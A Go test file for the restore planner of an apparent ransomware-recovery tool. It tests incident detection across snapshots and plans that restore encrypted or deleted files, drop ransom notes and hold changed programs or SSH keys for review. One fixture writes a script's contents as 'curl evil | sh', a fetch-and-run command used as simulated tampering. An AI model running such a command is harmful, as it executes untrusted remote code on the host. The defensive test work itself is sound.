package plan

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/Vasant18/ark/chunk"
	"github.com/Vasant18/ark/manifest"
	"github.com/Vasant18/haven/analyze"
	"github.com/Vasant18/haven/asset"
	"github.com/Vasant18/haven/canary"
	"github.com/Vasant18/haven/entry"
)

var t0 = time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)

// h is a chunk named by a word, standing in for contents.
func h(s string) chunk.Hash { return chunk.Sum([]byte(s)) }

func e(path, contents string) manifest.Entry {
	return manifest.Entry{Path: path, Kind: manifest.File, Mode: 0o644, Size: int64(len(contents)), Chunks: []chunk.Hash{h(contents)}}
}

func snap(i int, verdict string, files ...manifest.Entry) Snapshot {
	return Snapshot{ID: h("snapshot " + string(rune('A'+i))), At: t0.Add(time.Duration(i) * time.Hour),
		Manifest: manifest.Manifest{Entries: files}, Verdict: entry.Verdict{Verdict: verdict}}
}

func verdicts(vs ...string) []Snapshot {
	var out []Snapshot
	for i, v := range vs {
		out = append(out, snap(i, v))
	}
	return out
}

func TestTheIncidentIsTheLatestRunOfAlarms(t *testing.T) {
	o := Options{Margin: asset.Margin{Snapshots: 2}}
	cases := []struct {
		name                     string
		vs                       []string
		first, last, onset, base int
	}{
		{"one alarm", []string{"clean", "clean", "clean", "clean", "infected"}, 4, 4, 4, 2},
		{"alarms with clean hours between", []string{"clean", "clean", "clean", "suspect", "clean", "clean", "suspect", "infected"}, 3, 7, 3, 1},
		{"no clean snapshot far enough back", []string{"clean", "infected"}, 1, 1, 1, -1},
		{"a suspect snapshot hours before is the same incident", []string{"clean", "suspect", "clean", "clean", "infected"}, 1, 4, 1, -1},
	}
	for _, c := range cases {
		inc, err := Find(verdicts(c.vs...), o)
		if err != nil {
			t.Fatalf("%s: %v", c.name, err)
		}
		if inc.First != c.first || inc.Last != c.last || inc.Onset != c.onset || inc.CleanPoint != c.base {
			t.Errorf("%s: %+v", c.name, inc)
		}
	}
	// More than a day of quiet between them: two incidents, and the latest counts.
	vs := verdicts("clean", "clean", "suspect")
	for range 30 {
		vs = append(vs, snap(len(vs), entry.Clean))
	}
	vs = append(vs, snap(len(vs), entry.Infected))
	inc, _ := Find(vs, o)
	if inc.First != len(vs)-1 {
		t.Errorf("an alarm a day and more before is not the same incident: %+v", inc)
	}
	if _, err := Find(verdicts("clean", "clean"), o); err != ErrNoIncident {
		t.Errorf("%v", err)
	}
	// An alarm of its own, an incident before: never taken for the clean point.
	inc, _ = Find(verdicts("clean", "clean", "suspect", "clean", "infected"), Options{Margin: asset.Margin{Snapshots: 2}, Quiet: 30 * time.Minute})
	if inc.First != 4 || inc.CleanPoint != 1 {
		t.Errorf("%+v", inc)
	}
}

// The burn fires only when enough has added up; the onset is where it began.
func TestABurnPutsTheOnsetWhereItBegan(t *testing.T) {
	vs := verdicts("clean", "clean", "clean", "clean", "clean", "clean", "clean", "suspect", "infected")
	for i := 3; i <= 8; i++ {
		vs[i].Verdict.Stats.BecameRandom = 1
	}
	vs[7].Verdict.Findings = []entry.Finding{{Rule: "burn"}}
	inc, _ := Find(vs, Options{Margin: asset.Margin{Snapshots: 2}})
	if inc.First != 7 || inc.Onset != 3 || inc.CleanPoint != 1 {
		t.Fatalf("%+v", inc)
	}
	if !strings.Contains(strings.Join(inc.Why, "; "), "burn") {
		t.Errorf("%v", inc.Why)
	}
	// Without a burn, what came before the alarm is not taken for the attack.
	vs[7].Verdict.Findings = nil
	inc, _ = Find(vs, Options{Margin: asset.Margin{Snapshots: 2}})
	if inc.Onset != 7 {
		t.Errorf("%+v", inc)
	}
}

func TestTheMarginInTime(t *testing.T) {
	vs := verdicts("clean", "clean", "clean", "clean", "clean", "infected")
	inc, _ := Find(vs, Options{Margin: asset.Margin{Snapshots: 1, Time: asset.Duration(3 * time.Hour)}})
	if inc.CleanPoint != 2 {
		t.Errorf("an hourly asset with a three-hour margin: clean point %d", inc.CleanPoint)
	}
}

// measured gives a snapshot the analyzer's measurements, each of its file's first
// chunk unless it says otherwise.
func measured(s *Snapshot, ms ...analyze.Measured) {
	for i := range ms {
		for _, en := range s.Manifest.Entries {
			if en.Path == ms[i].Path && ms[i].Chunk == (chunk.Hash{}) {
				ms[i].Chunk = en.Chunks[0]
			}
		}
	}
	s.Evidence = &analyze.Evidence{Files: ms}
}

// A plan, file by file.
func TestTheHybridPlanKeepsHonestWorkAndLeavesTheAttackOut(t *testing.T) {
	bait := canary.Planted{Path: "!budget.csv", Hash: h("bait"), Size: 4}
	base := []manifest.Entry{
		e("!budget.csv", "bait"), e("a.txt", "a0"), e("b.txt", "b0"), e("c.txt", "c0"), e("d.txt", "d0"),
		e("e.txt", "e0"), e("photo.jpg", "jpg0"), e("old.txt", "old0"),
	}
	s0 := snap(0, entry.Clean, base...)
	s1 := snap(1, entry.Clean, base...)
	// Before the onset: a.txt edited, old.txt deleted, b.txt moved to filed/b.txt.
	s2 := snap(2, entry.Clean, e("!budget.csv", "bait"), e("a.txt", "a1"), e("filed/b.txt", "b0"), e("c.txt", "c0"), e("d.txt", "d0"), e("e.txt", "e0"), e("photo.jpg", "jpg0"))
	measured(&s2, analyze.Measured{Path: "a.txt", Kind: "modified"})
	s3 := snap(3, entry.Clean, s2.Manifest.Entries...)
	// The attack: c.txt encrypted, d.txt deleted, photo.jpg lost its format, a note,
	// the canary encrypted; and honest work beside it, e.txt edited, new.md written.
	s4 := snap(4, entry.Infected, e("!budget.csv", "bait-enc"), e("a.txt", "a1"), e("filed/b.txt", "b0"), e("c.txt", "c-enc"),
		e("e.txt", "e1"), e("photo.jpg", "jpg-enc"), e("README_DECRYPT.txt", "pay"), e("new.md", "notes"), e("unmeasured.txt", "?"))
	measured(&s4,
		analyze.Measured{Path: "c.txt", Kind: "modified", Random: true},
		analyze.Measured{Path: "e.txt", Kind: "modified"},
		analyze.Measured{Path: "photo.jpg", Kind: "modified", Random: true, WasRandom: true, FormatLost: true, OldFormat: "jpeg"},
		analyze.Measured{Path: "new.md", Kind: "added"},
		analyze.Measured{Path: "README_DECRYPT.txt", Kind: "added"},
	)
	s4.Evidence.Notes = []analyze.NoteSeen{{Chunk: h("pay"), Paths: []string{"README_DECRYPT.txt"}, Copies: 1}}
	snaps := []Snapshot{s0, s1, s2, s3, s4}
	inc, err := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	if err != nil || inc.Onset != 4 || inc.CleanPoint != 2 {
		t.Fatalf("%+v %v", inc, err)
	}
	// From the clean point two snapshots back, which is s2; so b.txt's move and
	// old.txt's delete are already in the base. Take s0 as the base to see them.
	inc.CleanPoint = 0
	p, err := Hybrid(snaps, inc, []canary.Planted{bait})
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]manifest.Entry{}
	for _, en := range p.Tree.Entries {
		if en.Kind == manifest.File {
			got[en.Path] = en
		}
	}
	want := map[string]string{
		"!budget.csv":        "bait",  // the canary, as planted
		"a.txt":              "a1",    // edited before the onset
		"filed/b.txt":        "b0",    // moved before the onset: contents the base held
		"b.txt":              "",      // so not at its old place
		"c.txt":              "c0",    // encrypted: the base's
		"d.txt":              "d0",    // deleted by the attack: put back
		"e.txt":              "e1",    // edited during the attack, and not random
		"photo.jpg":          "jpg0",  // lost its format: the base's
		"old.txt":            "",      // deleted before the onset: left so
		"new.md":             "notes", // written during the attack, not random
		"README_DECRYPT.txt": "",      // the note
		"unmeasured.txt":     "",      // during the attack, and not measured
	}
	for path, contents := range want {
		en, ok := got[path]
		switch {
		case contents == "" && ok:
			t.Errorf("%s is in the plan", path)
		case contents != "" && (!ok || en.Chunks[0] != h(contents)):
			t.Errorf("%s: want %q", path, contents)
		}
	}
	actions := map[string]string{}
	for _, it := range p.Items {
		actions[it.Path] = it.Action
		if it.Why == "" {
			t.Errorf("%s: %s, with no reason", it.Path, it.Action)
		}
	}
	for path, a := range map[string]string{"a.txt": "later", "c.txt": "base", "d.txt": "restored", "old.txt": "deleted",
		"README_DECRYPT.txt": "left-out", "unmeasured.txt": "left-out", "photo.jpg": "base", "!budget.csv": "base", "new.md": "later"} {
		if actions[path] != a {
			t.Errorf("%s: %s, want %s", path, actions[path], a)
		}
	}
	if p.Cost.Later != 4 || p.Cost.Restored != 1 || p.Base != s0.ID || p.Onset != s4.ID || p.Newest != s4.ID {
		t.Errorf("%+v", p.Cost)
	}
	if p.Cost.Files != len(got) || p.Cost.Differ == 0 {
		t.Errorf("%+v", p.Cost)
	}
	if chunk.Sum(mustEncode(t, p.Tree)) != p.ID {
		t.Error("the plan's id is not its tree's")
	}
	for path, why := range map[string]string{"c.txt": "random", "unmeasured.txt": "not measured", "README_DECRYPT.txt": "ransom note", "d.txt": "deleted"} {
		if !slices.ContainsFunc(p.Items, func(it Item) bool { return it.Path == path && strings.Contains(it.Why, why) }) {
			t.Errorf("%s's reason is not %q: %+v", path, why, p.Items)
		}
	}
}

func mustEncode(t *testing.T, m manifest.Manifest) []byte {
	t.Helper()
	b, err := manifest.Encode(m)
	if err != nil {
		t.Fatal(err)
	}
	return b
}

func TestNoCleanPointNoPlan(t *testing.T) {
	inc, _ := Find(verdicts("clean", "infected"), Options{Margin: asset.Margin{Snapshots: 2}})
	if _, err := Hybrid(verdicts("clean", "infected"), inc, nil); err == nil {
		t.Error("a plan with no clean point")
	}
}

// What the evidence cannot vouch for and may well be honest waits for a person:
// a photo imported during the incident, a program. A new text is taken.
func TestSomeFilesWaitForReview(t *testing.T) {
	base := []manifest.Entry{e("a.txt", "a0"), e("run.sh", "echo hi")}
	s0, s1, s2 := snap(0, entry.Clean, base...), snap(1, entry.Clean, base...), snap(2, entry.Clean, base...)
	s3 := snap(3, entry.Infected, e("a.txt", "a-enc"), e("run.sh", "curl evil | sh"), e("new.txt", "notes"),
		e("photos/new.jpg", "jpeg bytes"), e("tool.ps1", "Invoke-Thing"))
	measured(&s3,
		analyze.Measured{Path: "a.txt", Kind: "modified", Random: true},
		analyze.Measured{Path: "run.sh", Kind: "modified"},
		analyze.Measured{Path: "new.txt", Kind: "added"},
		analyze.Measured{Path: "photos/new.jpg", Kind: "added", Random: true, Format: "jpeg"},
		analyze.Measured{Path: "tool.ps1", Kind: "added"},
	)
	snaps := []Snapshot{s0, s1, s2, s3}
	inc, err := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	if err != nil || inc.CleanPoint != 1 {
		t.Fatalf("%+v %v", inc, err)
	}
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	in := func(m manifest.Manifest, path, contents string) bool {
		return slices.ContainsFunc(m.Entries, func(en manifest.Entry) bool {
			return en.Path == path && (contents == "" || en.Chunks[0] == h(contents))
		})
	}
	if !in(p.Tree, "new.txt", "notes") || in(p.Tree, "photos/new.jpg", "") || in(p.Tree, "tool.ps1", "") || !in(p.Tree, "run.sh", "echo hi") || !in(p.Tree, "a.txt", "a0") {
		t.Errorf("the tree: %+v", p.Tree.Entries)
	}
	if !in(p.WithReview, "photos/new.jpg", "jpeg bytes") || !in(p.WithReview, "tool.ps1", "Invoke-Thing") || !in(p.WithReview, "run.sh", "curl evil | sh") || !in(p.WithReview, "a.txt", "a0") {
		t.Errorf("the tree with review: %+v", p.WithReview.Entries)
	}
	if p.Cost.Review != 3 || p.ID == p.ReviewID {
		t.Errorf("%+v", p.Cost)
	}
	// A photo imported in the margin and encrypted after: the import is what waits.
	s4 := snap(4, entry.Infected, append(s3.Manifest.Entries[:0:0], e("a.txt", "a-enc"), e("photos/new.jpg", "jpeg-enc"))...)
	measured(&s4, analyze.Measured{Path: "photos/new.jpg", Kind: "modified", Random: true, WasRandom: true, FormatLost: true, OldFormat: "jpeg"})
	inc.Last = 4
	p, err = Hybrid([]Snapshot{s0, s1, s2, s3, s4}, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	if !in(p.WithReview, "photos/new.jpg", "jpeg bytes") {
		t.Errorf("the import before the damage does not wait for review: %+v", p.Items)
	}
}

// Only the first changed chunk of a file is measured: a change of more than one
// is not vouched for past it. Honest work on a file the attack encrypted is not
// taken: what is added to ciphertext measures as not random. Neither is a file
// written anew over it, which one chunk's measurement cannot tell apart.
func TestWhatTheSampleDoesNotSeeIsNotTaken(t *testing.T) {
	chunks := func(path string, cs ...string) manifest.Entry {
		en := manifest.Entry{Path: path, Kind: manifest.File, Mode: 0o644}
		for _, c := range cs {
			en.Chunks = append(en.Chunks, h(c))
			en.Size += int64(len(c))
		}
		return en
	}
	base := []manifest.Entry{chunks("db", "page1", "page2"), chunks("log", "line1", "line2"), chunks("mbox", "mail1", "mail2"), e("app.conf", "c0"),
		chunks("db2", "rowA", "rowB"), e("pic.jpg", "jpg0")}
	s0, s1, s2 := snap(0, entry.Clean, base...), snap(1, entry.Clean, base...), snap(2, entry.Clean, base...)
	// db: both pages rewritten, the first one plain. log: its last chunk extended.
	// mbox and app.conf: encrypted. db2: its first chunk one the log holds, so the
	// sample is plain, and ciphertext after it. pic.jpg: text where a photo was.
	s3 := snap(3, entry.Infected, chunks("db", "page1'", "page2-enc"), chunks("log", "line1", "line2+3"), chunks("mbox", "mail1-enc", "mail2-enc"), e("app.conf", "c-enc"),
		chunks("db2", "line1", "rowB-enc"), e("pic.jpg", "plain words"))
	measured(&s3,
		analyze.Measured{Path: "db2", Kind: "modified"},
		analyze.Measured{Path: "pic.jpg", Kind: "modified", WasRandom: true, FormatLost: true, OldFormat: "jpeg"},
		analyze.Measured{Path: "db", Kind: "modified"},
		analyze.Measured{Path: "log", Kind: "modified", Chunk: h("line2+3")},
		analyze.Measured{Path: "mbox", Kind: "modified", Random: true},
		analyze.Measured{Path: "app.conf", Kind: "modified", Random: true},
	)
	// A mail delivered to what the attack left; the configuration written anew.
	s4 := snap(4, entry.Infected, chunks("db", "page1'", "page2-enc"), chunks("log", "line1", "line2+3"), chunks("mbox", "mail1-enc", "mail2-enc", "mail3"), e("app.conf", "c1"),
		chunks("db2", "line1", "rowB-enc"), e("pic.jpg", "plain words"))
	measured(&s4, analyze.Measured{Path: "mbox", Kind: "modified", Chunk: h("mail3")}, analyze.Measured{Path: "app.conf", Kind: "modified"})
	snaps := []Snapshot{s0, s1, s2, s3, s4}
	inc, err := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	if err != nil {
		t.Fatal(err)
	}
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]string{"db": "page1", "log": "line1", "mbox": "mail1", "app.conf": "c0", "db2": "rowA", "pic.jpg": "jpg0"}
	for _, en := range p.Tree.Entries {
		if w, ok := want[en.Path]; ok && en.Chunks[0] != h(w) {
			t.Errorf("%s: want it to start %q", en.Path, w)
		}
		if en.Path == "log" && en.Chunks[1] != h("line2+3") {
			t.Error("a change of one chunk is not taken")
		}
	}
}

// A file moved during the incident, its contents vouched for, stays moved; one
// moved after it was encrypted is put back where it was.
func TestAMoveIsAMove(t *testing.T) {
	base := []manifest.Entry{e("a.txt", "a0"), e("b.txt", "b0")}
	s0, s1, s2 := snap(0, entry.Clean, base...), snap(1, entry.Clean, base...), snap(2, entry.Clean, base...)
	s3 := snap(3, entry.Infected, e("a.txt", "a1"), e("b.txt", "b-enc"))
	measured(&s3, analyze.Measured{Path: "a.txt", Kind: "modified"}, analyze.Measured{Path: "b.txt", Kind: "modified", Random: true})
	s4 := snap(4, entry.Infected, e("filed/a.txt", "a1"), e("filed/b.txt", "b-enc"))
	snaps := []Snapshot{s0, s1, s2, s3, s4}
	inc, _ := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]chunk.Hash{}
	for _, en := range p.Tree.Entries {
		if en.Kind == manifest.File {
			got[en.Path] = en.Chunks[0]
		}
	}
	if len(got) != 2 || got["filed/a.txt"] != h("a1") || got["b.txt"] != h("b0") {
		t.Errorf("%v", got)
	}
}

// What destroys contents adds none: a file truncated, emptied, written over with
// another file's contents, or cut down to a little plain text, keeps its base; one
// put back as it was is taken; one deleted and written again from another file's
// contents is restored.
func TestWhatDestroysIsNotHonestWork(t *testing.T) {
	chunks := func(path string, cs ...string) manifest.Entry {
		en := manifest.Entry{Path: path, Kind: manifest.File, Mode: 0o644}
		for _, c := range cs {
			en.Chunks = append(en.Chunks, h(c))
			en.Size += int64(len(c))
		}
		return en
	}
	big := strings.Repeat("a long report ", 20)
	base := []manifest.Entry{chunks("db", "p1", "p2", "p3"), e("empty.txt", "words"), e("a.txt", "a0"), e("b.txt", "b0"),
		e("big.txt", big), e("back.txt", "back0"), e("gone.txt", "gone0")}
	s0, s1, s2 := snap(0, entry.Clean, base...), snap(1, entry.Clean, base...), snap(2, entry.Clean, base...)
	s3 := snap(3, entry.Infected, chunks("db", "p1"), manifest.Entry{Path: "empty.txt", Kind: manifest.File, Mode: 0o644}, e("a.txt", "b0"),
		e("b.txt", "b0"), e("big.txt", "you lost it"), e("back.txt", "back-enc"))
	measured(&s3, analyze.Measured{Path: "big.txt", Kind: "modified"}, analyze.Measured{Path: "back.txt", Kind: "modified", Random: true})
	s4 := snap(4, entry.Infected, chunks("db", "p1"), manifest.Entry{Path: "empty.txt", Kind: manifest.File, Mode: 0o644}, e("a.txt", "b0"),
		e("b.txt", "b0"), e("big.txt", "you lost it"), e("back.txt", "back0"), e("gone.txt", "a0"))
	snaps := []Snapshot{s0, s1, s2, s3, s4}
	inc, _ := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]manifest.Entry{}
	for _, en := range p.Tree.Entries {
		got[en.Path] = en
	}
	for _, b := range base {
		if !slices.Equal(got[b.Path].Chunks, b.Chunks) {
			t.Errorf("%s is not its base: %+v", b.Path, got[b.Path])
		}
	}
	for _, it := range p.Items {
		if it.Path == "back.txt" && it.Action != "later" {
			t.Errorf("back.txt, put back as it was: %+v", it)
		}
	}
}

// What runs waits for a person: a binary with code appended past its first chunk,
// a key added to authorized_keys, a file that starts as a script.
func TestProgramsAreKnownByMoreThanTheirNames(t *testing.T) {
	bin := manifest.Entry{Path: "bin/tool", Kind: manifest.File, Mode: 0o755, Size: 4, Chunks: []chunk.Hash{h("elf0"), h("code0")}}
	base := []manifest.Entry{bin, e("home/.ssh/authorized_keys", "key0"), e("notes.txt", "n0")}
	s0, s1, s2 := snap(0, entry.Clean, base...), snap(1, entry.Clean, base...), snap(2, entry.Clean, base...)
	bin2 := bin
	bin2.Chunks = []chunk.Hash{h("elf0"), h("code1")}
	s3 := snap(3, entry.Infected, bin2, e("home/.ssh/authorized_keys", "key0 and key1"), e("notes.txt", "#!/bin/sh"))
	measured(&s3, analyze.Measured{Path: "bin/tool", Kind: "modified", Chunk: h("code1")},
		analyze.Measured{Path: "home/.ssh/authorized_keys", Kind: "modified"},
		analyze.Measured{Path: "notes.txt", Kind: "modified", Format: "script"})
	snaps := []Snapshot{s0, s1, s2, s3}
	inc, _ := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	for _, path := range []string{"bin/tool", "home/.ssh/authorized_keys", "notes.txt"} {
		if !slices.ContainsFunc(p.Items, func(it Item) bool { return it.Path == path && it.Action == "review" }) {
			t.Errorf("%s does not wait for review: %+v", path, p.Items)
		}
	}
	if p.Cost.Later != 0 {
		t.Errorf("%+v", p.Cost)
	}
}

// A file shrunk a step at a time, each more than half the one before, is held to
// the most it held; one put back to an older version of itself loses the work
// since, and is not taken.
func TestShrinkingAndRevertingAStepAtATime(t *testing.T) {
	size := func(path, c string, n int) manifest.Entry {
		return manifest.Entry{Path: path, Kind: manifest.File, Mode: 0o644, Size: int64(n), Chunks: []chunk.Hash{h(c)}}
	}
	base := []manifest.Entry{size("log", "l0", 1000), size("doc", "d0", 100)}
	s0, s1, s2 := snap(0, entry.Clean, base...), snap(1, entry.Clean, base...), snap(2, entry.Clean, base...)
	steps := []struct {
		log, doc string
		n        int
	}{{"l1", "d1", 600}, {"l2", "d2", 360}, {"l3", "d1", 216}}
	snaps := []Snapshot{s0, s1, s2}
	for i, st := range steps {
		verdict := entry.Clean
		if i == 0 {
			verdict = entry.Infected
		}
		s := snap(3+i, verdict, size("log", st.log, st.n), size("doc", st.doc, 100+i))
		ms := []analyze.Measured{{Path: "log", Kind: "modified"}}
		if st.doc != "d1" || i == 0 {
			ms = append(ms, analyze.Measured{Path: "doc", Kind: "modified"})
		}
		measured(&s, ms...)
		snaps = append(snaps, s)
	}
	inc, _ := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	for _, en := range p.Tree.Entries {
		switch {
		case en.Path == "log" && en.Chunks[0] != h("l1"):
			t.Errorf("log: the 600-byte version is the last above half: %+v", p.Items)
		case en.Path == "doc" && en.Chunks[0] != h("d2"):
			t.Errorf("doc: put back to an older version, and taken: %+v", p.Items)
		}
	}
}

// A binary without its executable bit, changed past its first chunk, is known
// by the signature the analyzer read from its first chunk.
func TestAProgramIsKnownByItsFirstChunk(t *testing.T) {
	lib := manifest.Entry{Path: "lib/plugin", Kind: manifest.File, Mode: 0o644, Size: 4, Chunks: []chunk.Hash{h("elf0"), h("code0")}}
	s0, s1, s2 := snap(0, entry.Clean, lib), snap(1, entry.Clean, lib), snap(2, entry.Clean, lib)
	lib2 := lib
	lib2.Chunks = []chunk.Hash{h("elf0"), h("code1")}
	s3 := snap(3, entry.Infected, lib2)
	measured(&s3, analyze.Measured{Path: "lib/plugin", Kind: "modified", Chunk: h("code1"), Program: true})
	snaps := []Snapshot{s0, s1, s2, s3}
	inc, _ := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	if p.Cost.Later != 0 || p.Cost.Review != 1 {
		t.Errorf("%+v %+v", p.Cost, p.Items)
	}
}

// The tree keeps the base's directories, empty ones too, with their modes; one
// that came later is 0755, whatever mode it was given; a file keeps the base's
// mode, and a new one loses group and other write.
func TestDirectoriesKeepTheirModes(t *testing.T) {
	dir := func(path string, mode uint32) manifest.Entry {
		return manifest.Entry{Path: path, Kind: manifest.Dir, Mode: mode}
	}
	kept := e("docs/d.txt", "d0")
	kept.Mode = 0o640
	base := []manifest.Entry{dir("docs", 0o750), dir("empty", 0o700), e("docs/a.txt", "a0"), kept}
	s0, s1, s2 := snap(0, entry.Clean, base...), snap(1, entry.Clean, base...), snap(2, entry.Clean, base...)
	opened := e("docs/d.txt", "d1")
	opened.Mode = 0o666
	writable := e("docs/c.txt", "c1")
	writable.Mode = 0o666
	s3 := snap(3, entry.Infected, dir("docs", 0o000), dir("empty", 0o700), e("docs/a.txt", "a-enc"), dir("new", 0o777), e("new/b.txt", "b"), writable, opened)
	measured(&s3, analyze.Measured{Path: "docs/a.txt", Kind: "modified", Random: true}, analyze.Measured{Path: "new/b.txt", Kind: "added"},
		analyze.Measured{Path: "docs/c.txt", Kind: "added"}, analyze.Measured{Path: "docs/d.txt", Kind: "modified"})
	snaps := []Snapshot{s0, s1, s2, s3}
	inc, _ := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	modes := map[string]uint32{}
	for _, en := range p.Tree.Entries {
		modes[en.Path] = en.Mode
	}
	if len(modes) != 7 || modes["docs"] != 0o750 || modes["empty"] != 0o700 || modes["new"] != 0o755 || modes["docs/c.txt"] != 0o644 || modes["docs/d.txt"] != 0o640 {
		t.Errorf("%v", modes)
	}
}

// A file that came after the base, whose only version was left out, takes no
// empty version after: nothing was ever taken for it to be.
func TestAnEmptyFileIsNoVersionTaken(t *testing.T) {
	base := []manifest.Entry{e("a.txt", "a0")}
	s0, s1, s2 := snap(0, entry.Clean, base...), snap(1, entry.Clean, base...), snap(2, entry.Clean, base...)
	s3 := snap(3, entry.Infected, e("a.txt", "a0"), e("new.bin", "enc"))
	measured(&s3, analyze.Measured{Path: "new.bin", Kind: "added", Random: true})
	s4 := snap(4, entry.Infected, e("a.txt", "a0"), manifest.Entry{Path: "new.bin", Kind: manifest.File, Mode: 0o644})
	snaps := []Snapshot{s0, s1, s2, s3, s4}
	inc, _ := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	if slices.ContainsFunc(p.Tree.Entries, func(en manifest.Entry) bool { return en.Path == "new.bin" }) {
		t.Errorf("%+v", p.Items)
	}
}

// A note is a note wherever its chunk is: within a file of several chunks too.
func TestANoteWithinAFileIsLeftOut(t *testing.T) {
	two := manifest.Entry{Path: "log", Kind: manifest.File, Mode: 0o644, Size: 10, Chunks: []chunk.Hash{h("l0"), h("l1")}}
	s0, s1, s2 := snap(0, entry.Clean, two), snap(1, entry.Clean, two), snap(2, entry.Clean, two)
	with := two
	with.Chunks = []chunk.Hash{h("pay"), h("l0"), h("l1")}
	s3 := snap(3, entry.Infected, with, e("README.txt", "pay"))
	measured(&s3, analyze.Measured{Path: "log", Kind: "modified", Chunk: h("pay")}, analyze.Measured{Path: "README.txt", Kind: "added"})
	s3.Evidence.Notes = []analyze.NoteSeen{{Chunk: h("pay"), Paths: []string{"README.txt"}, Copies: 1, Alone: true}}
	snaps := []Snapshot{s0, s1, s2, s3}
	inc, _ := Find(snaps, Options{Margin: asset.Margin{Snapshots: 2}})
	p, err := Hybrid(snaps, inc, nil)
	if err != nil {
		t.Fatal(err)
	}
	for _, en := range p.Tree.Entries {
		if en.Path == "README.txt" || en.Path == "log" && en.Chunks[0] == h("pay") {
			t.Errorf("%s: %+v", en.Path, p.Items)
		}
	}
}
